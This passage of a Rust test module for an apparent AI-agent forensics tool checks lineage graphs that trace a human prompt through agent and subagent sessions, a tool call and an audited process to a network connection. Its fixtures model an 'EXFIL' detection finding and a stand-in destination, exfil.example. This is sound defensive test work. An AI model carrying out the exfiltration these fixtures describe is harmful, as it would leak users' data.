                    ..Default::default()
                },
                Finding {
                    rule_id: "EXFIL".into(),
                    evidence_refs: vec![
                        ".claude/projects/p/S1.jsonl:4 (artifact abcdef012345, offset 0)".into(),
                    ],
                    ..Default::default()
                },
            ],
        }
    }

    fn edge_of<'a>(g: &'a Graph, from: &str, to: &str, rel: &str) -> Option<&'a Edge> {
        g.edges
            .iter()
            .find(|e| e.from == from && e.to == to && e.relation == rel)
    }
    fn node_of<'a>(g: &'a Graph, id: &str) -> Option<&'a Node> {
        g.nodes.iter().find(|n| n.id == id)
    }

    #[test]
    fn chain_from_human_to_network_with_bases() {
        let g = build(fixture(), Options::default()).unwrap();
        let h = edge_of(&g, "human:.claude", "agent:main:S1", "prompted").unwrap();
        assert!(h.basis.contains("login file .claude.json"), "{}", h.basis);
        assert_eq!(h.refs[0].line, 1);
        let sp = edge_of(&g, "agent:main:S1", "agent:sub1", "spawned").unwrap();
        assert_eq!(sp.basis, BASIS_SPAWN_MATCH);
        assert_eq!(sp.refs[0].event_id, "e3");
        assert_eq!(node_of(&g, "agent:sub1").unwrap().kind, KIND_SUBAGENT);
        let inv = edge_of(&g, "agent:sub1", "tool:e4", "invoked").unwrap();
        assert_eq!(inv.basis, BASIS_AGENT_ID);
        assert_eq!(inv.state, agentdfir_schema::STATE_CORROBORATED);
        let ex = edge_of(&g, "tool:e4", "process:auditd:audit.log:9", "executed_as").unwrap();
        assert_eq!(ex.confidence, "HIGH");
        assert!(
            ex.basis
                .contains("correlated within ±3s: same command line"),
            "{}",
            ex.basis
        );
        assert_eq!(ex.refs.len(), 2);
        assert_eq!(ex.refs[1].external, "auditd audit.log:9");
        assert!(edge_of(
            &g,
            "process:auditd:audit.log:9",
            "network:203.0.113.9",
            "connected_to"
        )
        .is_some());
        assert!(edge_of(
            &g,
            "process:auditd:audit.log:9",
            "process:auditd:audit.log:11",
            "child_process"
        )
        .is_some());
        assert!(edge_of(&g, "tool:e4", "network:exfil.example", "named_destination").is_some());
        // Host-witness write produces an outcome node.
        assert!(node_of(&g, "outcome:file_written:/w/notes.txt").is_some());
        // Orphan agent is marked.
        assert_eq!(
            node_of(&g, "agent:orph")
                .unwrap()
                .attrs
                .get("parent")
                .map(String::as_str),
            Some("UNKNOWN")
        );
    }

    #[test]
    fn finding_scope_and_renderers() {
        let mut input = fixture();
        input.findings = vec![Finding {
            rule_id: "EXFIL".into(),
            evidence_refs: vec![
                ".claude/projects/p/S1.jsonl:4 (artifact abcdef012345, offset 0)".into(),
            ],
            ..Default::default()
        }];
        let g = build(
            input,
            Options {
                finding: "EXFIL".into(),
                ..Default::default()
            },
        )
        .unwrap();
        assert!(!g.nodes.is_empty());
        let mut buf = Vec::new();
        write_text(&mut buf, &g).unwrap();
        assert!(String::from_utf8_lossy(&buf).contains("Lineage for case C1"));
        let mut buf = Vec::new();
        write_mermaid(&mut buf, &g).unwrap();
        assert!(String::from_utf8_lossy(&buf).starts_with("flowchart LR"));
        let mut buf = Vec::new();
        write_dot(&mut buf, &g).unwrap();
        assert!(String::from_utf8_lossy(&buf).starts_with("digraph lineage"));
    }

    #[test]
    fn session_scope_errors_when_empty() {
        let mut input = fixture();
        input.events.clear();
        assert!(build(
            input,
            Options {
                session_id: "nope".into(),
                ..Default::default()
            }
        )
        .is_err());
    }

    #[test]
    fn stub_build_lineage_keeps_shape() {
        let g = build_lineage("claude", "shell", "example.com");
        assert_eq!(g.nodes.len(), 4);
        assert_eq!(g.edges.len(), 3);
    }

    #[test]
    fn rfc3339_roundtrip() {
        let (secs, nanos) = parse_rfc3339("2026-10-02T13:00:11.5Z").unwrap();
        assert_eq!(nanos, 500_000_000);
        assert_eq!(format_rfc3339(secs), "2026-10-02T13:00:11Z");
        assert_eq!(format_rfc3339_nano(secs, nanos), "2026-10-02T13:00:11.5Z");
        assert_eq!(parse_rfc3339("2026-10-02T15:00:11+02:00"), Some((secs, 0)));
    }
}
